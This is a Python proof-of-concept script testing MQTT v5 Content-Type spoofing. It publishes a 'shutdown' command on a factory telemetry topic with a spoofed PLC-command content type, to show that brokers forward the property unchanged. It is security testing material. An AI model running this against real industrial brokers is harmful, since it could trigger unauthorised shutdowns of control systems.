#!/usr/bin/env python3
"""
PoC #15 — PUBLISH Content-Type Spoofing (MQTT v5.0)

Vulnerability:
  MQTT v5 Content Type property is forwarded verbatim by brokers.
  If downstream systems use Content Type for routing or parser
  selection (e.g., treating 'application/vnd.factory.plc-command+json'
  differently from 'application/json'), an attacker can inject
  commands on a telemetry topic by spoofing the Content Type to
  trigger the command-processing pipeline.

Tests:
  Control: Normal telemetry with 'application/json'
  Attack:  Shutdown command with spoofed 'application/vnd.factory.plc-command+json'

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
TOPIC = "factory/plc/status"
NORMAL_CT = "application/json"
ATTACK_CT = "application/vnd.factory.plc-command+json"


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def connect_wait(client, host, port):
    evt = threading.Event()
    client.on_connect = lambda *a: evt.set()
    client.connect(host, port, clean_start=True)
    client.loop_start()
    return evt.wait(timeout=15)


def publish_and_check(args, label, payload, content_type):
    received = []
    received_ct = {}
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append(msg.payload.decode())
        if msg.properties and hasattr(msg.properties, 'ContentType') and msg.properties.ContentType:
            received_ct["ct"] = msg.properties.ContentType
        evt.set()

    sub = make_client(args, f"monitor-{label}")
    sub.on_message = on_msg
    if not connect_wait(sub, args.host, args.port):
        log(f"[ERROR] Subscriber {label} could not connect")
        return {"received": False, "payload": None, "content_type": None}
    sub.subscribe(TOPIC, qos=1)
    time.sleep(1)

    pub = make_client(args, f"pub-{label}")
    if not connect_wait(pub, args.host, args.port):
        log(f"[ERROR] Publisher {label} could not connect")
        sub.loop_stop(); sub.disconnect()
        return {"received": False, "payload": None, "content_type": None}

    props = Properties(PacketTypes.PUBLISH)
    props.ContentType = content_type
    props.PayloadFormatIndicator = 1
    pub.publish(TOPIC, payload, qos=1, properties=props)
    log(f"Published with Content-Type: '{content_type}'")
    log(f"  Payload: {payload}")

    got = evt.wait(timeout=10)
    pub.loop_stop(); pub.disconnect()
    sub.loop_stop(); sub.disconnect()

    return {
        "received": got,
        "payload": received[0] if received else None,
        "content_type": received_ct.get("ct"),
    }


def main():
    parser = argparse.ArgumentParser(
        description="PoC #15 — Content-Type Spoofing")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #15 — Content-Type Spoofing")
    log(f"Target: {args.host}:{args.port}")

    normal_payload = json.dumps({"status": "running", "temperature": 72.5})
    attack_payload = json.dumps({"command": "shutdown", "reason": "emergency stop"})

    # Control: normal telemetry
    banner("Control: Normal telemetry with standard Content-Type")
    r1 = publish_and_check(args, "control", normal_payload, NORMAL_CT)
    if r1["received"]:
        log(f"Subscriber received:")
        log(f"  Payload:      {r1['payload']}")
        log(f"  Content-Type: {r1['content_type']}")
        ct_match1 = r1["content_type"] == NORMAL_CT
        log(f"[{'PASS' if ct_match1 else 'FAIL'}] Content-Type = '{NORMAL_CT}'")
    else:
        log("[FAIL] No message received")
        ct_match1 = False

    time.sleep(1)

    # Attack: command with spoofed Content-Type
    banner("Attack: Command payload with spoofed Content-Type")
    r2 = publish_and_check(args, "attack", attack_payload, ATTACK_CT)
    if r2["received"]:
        log(f"Subscriber received:")
        log(f"  Payload:      {r2['payload']}")
        log(f"  Content-Type: {r2['content_type']}")
        ct_match2 = r2["content_type"] == ATTACK_CT
        log(f"[{'PASS' if ct_match2 else 'FAIL'}] Content-Type = '{ATTACK_CT}'")
    else:
        log("[FAIL] No message received")
        ct_match2 = False

    # Summary
    banner("SUMMARY")
    log(f"Control (normal CT forwarded):  {'PASS' if ct_match1 else 'FAIL'}")
    log(f"Attack  (spoofed CT forwarded): {'PASS' if ct_match2 else 'FAIL'}")
    log("")

    if ct_match1 and ct_match2:
        log("[VULNERABILITY CONFIRMED] Content-Type Spoofing")
        log("")
        log(f"Normal:  '{NORMAL_CT}' -> subscriber sees '{r1['content_type']}'")
        log(f"Spoofed: '{ATTACK_CT}' -> subscriber sees '{r2['content_type']}'")
        log("")
        log("The broker forwards Content-Type unchanged (per MQTT v5 spec).")
        log("An attacker can spoof the Content-Type to trigger different")
        log("processing pipelines in downstream systems, e.g.:")
        log("  - 'application/json' → telemetry ingestion (safe)")
        log("  - 'application/vnd.factory.plc-command+json' → PLC command execution (dangerous)")
        log("")
        log("A shutdown command on a telemetry topic could be executed")
        log("if the downstream parser selects handler based on Content-Type.")
        return 0
    else:
        log("[NOT CONFIRMED]")
        return 1


if __name__ == "__main__":
    sys.exit(main())
